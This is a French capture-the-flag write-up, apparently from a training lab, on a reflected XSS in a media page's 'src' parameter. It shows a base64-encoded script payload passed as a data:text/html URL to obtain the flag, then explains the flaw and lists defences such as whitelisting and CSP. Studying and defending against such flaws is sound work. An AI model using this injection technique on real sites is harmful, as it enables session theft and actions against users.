# 05 - Page media XSS via `src`

## Description de la faille

Depuis la page d’accueil, la dernière image est cliquable et redirige vers la page :

- `/?page=media&src=nsa`

Le paramètre `src` sert à choisir la ressource affichée sur la page (ex: une image).  
Le problème est que l’application réinjecte la valeur de `src` dans le HTML **sans validation/filtrage correct**.  
En fournissant une valeur contrôlée par l’utilisateur, il est possible de forcer le navigateur à charger une ressource de type `data:` contenant du HTML/JavaScript.

Résultat : exécution de JavaScript dans le navigateur (**XSS**) et obtention du flag.

## Étapes de reproduction

1. Depuis la page d’accueil, cliquer sur la dernière image (exemple de lien) :
   ```html
   <a href="?page=media&amp;src=nsa"><img src="images/nsa_prism.jpg" alt=""></a>
   ```
2. Observer l’URL de la page média :
   - `/?page=media&src=nsa`
3. Encoder un payload JavaScript en base64 :
   ```bash
   echo "<script>alert(attaque xss)</script>" | base64
   PHNjcmlwdD5hbGVydChhdHRhcXVlIHhzcyk8L3NjcmlwdD4K
   ```
4. Remplacer `src` par une `data:` URL en base64 :
   - `src=data:text/html;base64,PHNjcmlwdD5hbGVydChhdHRhcXVlIHhzcyk8L3NjcmlwdD4K`
5. Charger l’URL modifiée.
6. l’application renvoie le flag.

## Bonus - Explications détaillé

Cette vulnérabilité est une **XSS (Cross-Site Scripting)** due à une **mauvaise gestion des entrées utilisateur**.  
Le paramètre `src` est utilisé pour construire une partie du HTML (par exemple un attribut `src` d’image/iframe/object).  
Si l’application ne restreint pas strictement les valeurs possibles, un attaquant peut fournir une URL spéciale, comme une `data:` URL, qui embarque du contenu contrôlé.

Pourquoi `data:text/html;base64,...` est dangereux :
- `data:` permet d’intégrer directement une ressource dans l’URL.
- `text/html` indique au navigateur que le contenu est du HTML.
- Le HTML contient un `<script>...</script>` qui s’exécute dans le contexte du site vulnérable.

Dans un contexte réel, une XSS peut permettre :
- Vol de sessions (cookies, tokens) si non protégés.
- Actions à la place de l’utilisateur (CSRF-like via XSS).
- Exfiltration de données affichées, keylogging, phishing, etc.

Pour s’en protéger :
- **Liste blanche** côté serveur : `src` ne doit accepter que des identifiants connus (ex: `nsa`) mappés vers des fichiers internes, jamais une URL libre.
- Bloquer/filtrer les schémas dangereux (`data:`, `javascript:`, etc.) et imposer un format attendu.
- Échapper correctement les sorties HTML (context-aware escaping) si une valeur doit être affichée.
- Ajouter une **Content Security Policy (CSP)** stricte pour limiter l’exécution de scripts injectés.
- Tester régulièrement avec des payloads XSS (audit, tests automatisés).